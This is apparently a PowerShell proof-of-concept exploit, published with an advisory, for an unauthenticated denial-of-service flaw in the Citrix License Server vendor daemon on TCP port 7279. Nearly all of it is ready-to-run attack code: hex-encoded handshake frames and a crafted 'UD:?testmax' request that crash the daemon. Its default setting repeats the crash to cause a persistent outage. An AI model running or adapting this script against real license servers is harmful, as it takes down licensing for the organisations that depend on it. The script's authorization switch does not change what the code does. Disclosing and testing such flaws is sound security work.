#requires -Version 5.1
<#
.SYNOPSIS
    Authorized PoC for the Citrix Licensing vendor-daemon UD "?testmax" unbounded-write DoS.

.DESCRIPTION
    Sends the unauthenticated vendor-daemon handshake followed by a UD request containing
    "UD:?testmax <Count>" to TCP/7279. A large count triggers an unbounded write in
    vdxudlic.dll and crashes CITRIX.exe. Repeated triggers exhaust lmgrd's vendor-daemon
    restart budget and leave TCP/7279 down until the Citrix Licensing service is restarted.

    Fixed in Citrix License Server for Windows 11.17.2.0 Build 57100 (2026-12-08).
    Affected: Windows License Server builds before 11.17.2.0 Build 57100.

    This script sends a denial-of-service payload. Use it only against a lab or a system
    you own or have explicit written permission to test. The default is a persistent
    outage (15 triggers, 1.5 s apart). Use -Repeat 1 for one transient crash.

.PARAMETER Target
    License Server hostname or IP. Default: 127.0.0.1.

.PARAMETER Port
    Vendor-daemon TCP port. Default: 7279.

.PARAMETER Count
    Value sent in the UD:?testmax request. Default: 100000.

.PARAMETER Repeat
    Number of trigger attempts. Default: 15 (persistent). Use 1 for a single transient crash.

.PARAMETER IntervalMs
    Delay between attempts in milliseconds. Default: 1500.

.PARAMETER Acknowledge
    Required confirmation that you are authorized to test the target.

.EXAMPLE
    PS> .\citrix_testmax_dos.ps1 -Target 10.0.0.10 -Repeat 1 -Acknowledge

    One transient trigger.

.EXAMPLE
    PS> .\citrix_testmax_dos.ps1 -Target 10.0.0.10 -Acknowledge

    Default persistent sequence: 15 triggers, 1.5 s apart.

.NOTES
    Advisory: CLS-TESTMAX-2026-01
    Fixed:    Citrix License Server for Windows 11.17.2.0 Build 57100
    CVE:      none assigned as of 2026-12-11
    License:  MIT
#>
[CmdletBinding()]
param(
    [string]$Target = '127.0.0.1',

    [ValidateRange(1, 65535)]
    [int]$Port = 7279,

    [ValidateRange(1, 100000000)]
    [int]$Count = 100000,

    [ValidateRange(1, 1000)]
    [int]$Repeat = 15,

    [ValidateRange(0, 600000)]
    [int]$IntervalMs = 1500,

    [switch]$Acknowledge
)

$ErrorActionPreference = 'Stop'

if (-not $Acknowledge) {
    Write-Warning 'This script sends a denial-of-service payload to a Citrix Licensing vendor daemon.'
    Write-Host 'Use only on systems you own or are explicitly authorized to test.'
    Write-Host 'Re-run with -Acknowledge to continue.'
    exit 3
}

function Convert-HexToBytes([string]$hex) {
    $hex = ($hex -replace '\s', '')
    if ($hex.Length % 2 -ne 0) { throw "odd hex length" }
    $bytes = New-Object byte[] ($hex.Length / 2)
    for ($i = 0; $i -lt $bytes.Length; $i++) {
        $bytes[$i] = [Convert]::ToByte($hex.Substring($i * 2, 2), 16)
    }
    return $bytes
}

# Frame 1: 147-byte vendor-daemon handshake (CVAD / CITRIX / 17360)
$frame1 = Convert-HexToBytes @'
68193133200000000000000000000000
00000000000000000043564144000000
00000000000000000000000000000000
00000000000000000000434954524958
00000000002000000000000000000000
00000000000000000000000000000000
00000000000054000000000000000000
00000000313733363000000000006938
365f6e33000000000000000b11373800
313400
'@

# Frame 2: 36-byte follow-up
$frame2 = Convert-HexToBytes @'
2f371d8a002401416ae8d59ca980000f
00000000000000000000000000000000
00000000
'@

# Frame 3: 168-byte UD request; header + 4 zero bytes + payload + padding
$udHeader = Convert-HexToBytes '2f3531ec00a801446ae8d59da980000f'
$payload = [Text.Encoding]::ASCII.GetBytes("UD:?testmax $Count")
$frame3 = New-Object byte[] 168
[Array]::Copy($udHeader, 0, $frame3, 0, $udHeader.Length)
[Array]::Copy($payload, 0, $frame3, $udHeader.Length + 4, $payload.Length)

$frames = @($frame1, $frame2, $frame3)

function Send-TestmaxOnce {
    $client = New-Object System.Net.Sockets.TcpClient
    try {
        $client.Connect($Target, $Port)
    }
    catch {
        return $false
    }

    try {
        $stream = $client.GetStream()
        $stream.ReadTimeout = 2000
        $stream.WriteTimeout = 2000
        for ($i = 0; $i -lt $frames.Count; $i++) {
            $stream.Write($frames[$i], 0, $frames[$i].Length)
            $stream.Flush()
            Start-Sleep -Milliseconds 100
            try {
                if ($stream.DataAvailable) {
                    $buf = New-Object byte[] 4096
                    $null = $stream.Read($buf, 0, $buf.Length)
                }
            } catch {
                Write-Host ("[*] connection reset after frame {0} (daemon crashed)" -f ($i + 1))
                return $true
            }
        }
        return $true
    }
    finally {
        try { $client.Close() } catch { }
    }
}

Write-Host ("[*] target {0}:{1}" -f $Target, $Port)
Write-Host ("[*] count  {0}, repeat {1}, interval {2} ms" -f $Count, $Repeat, $IntervalMs)

$ok = 0
for ($attempt = 1; $attempt -le $Repeat; $attempt++) {
    Write-Host ("[*] attempt {0}/{1}" -f $attempt, $Repeat)
    if (-not (Send-TestmaxOnce)) {
        Write-Host "[!] connection failed; vendor daemon is likely down"
        break
    }
    $ok++
    if ($attempt -lt $Repeat) { Start-Sleep -Milliseconds $IntervalMs }
}

Write-Host ("[*] successful triggers: {0}" -f $ok)
Write-Host "[*] a single trigger is transient; repeated triggers can leave 7279 down until 'Citrix Licensing' is restarted"
if ($ok -eq 0) { exit 2 }
exit 0
